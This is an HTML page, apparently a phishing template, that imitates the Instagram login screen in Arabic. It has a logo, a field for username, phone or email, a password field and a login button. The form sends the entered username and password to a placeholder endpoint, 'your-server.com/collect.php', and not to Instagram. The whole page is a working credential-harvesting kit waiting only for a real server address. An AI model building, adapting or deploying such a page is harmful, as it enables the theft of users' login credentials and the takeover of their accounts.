<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>إنستغرام - تسجيل الدخول</title>
    <style>
        body {
            font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
            background-color: #fafafa;
            display: flex;
            justify-content: center;
            align-items: center;
            height: 100vh;
            margin: 0;
        }
        .container {
            background-color: white;
            border: 1px solid #dbdbdb;
            padding: 40px;
            width: 350px;
            text-align: center;
        }
        h2 {
            margin-bottom: 20px;
            color: #262626;
        }
        input {
            width: 100%;
            padding: 10px;
            margin: 10px 0;
            border: 1px solid #dbdbdb;
            border-radius: 3px;
            box-sizing: border-box;
        }
        button {
            width: 100%;
            padding: 10px;
            background-color: #0095f6;
            color: white;
            border: none;
            border-radius: 3px;
            font-weight: bold;
            cursor: pointer;
            margin-top: 10px;
        }
        button:hover {
            background-color: #0081d6;
        }
        .logo {
            font-size: 2rem;
            margin-bottom: 20px;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="logo">Instagram</div>
        <form id="loginForm" action="https://your-server.com/collect.php" method="POST">
            <input type="text" name="username" placeholder="رقم الهاتف أو البريد الإلكتروني أو اسم المستخدم" required>
            <input type="password" name="password" placeholder="كلمة المرور" required>
            <button type="submit">تسجيل الدخول</button>
        </form>
        <p style="font-size: 0.8rem; color: #8e8e8e; margin-top: 20px;">هل نسيت كلمة المرور؟</p>
    </div>
</body>
</html>
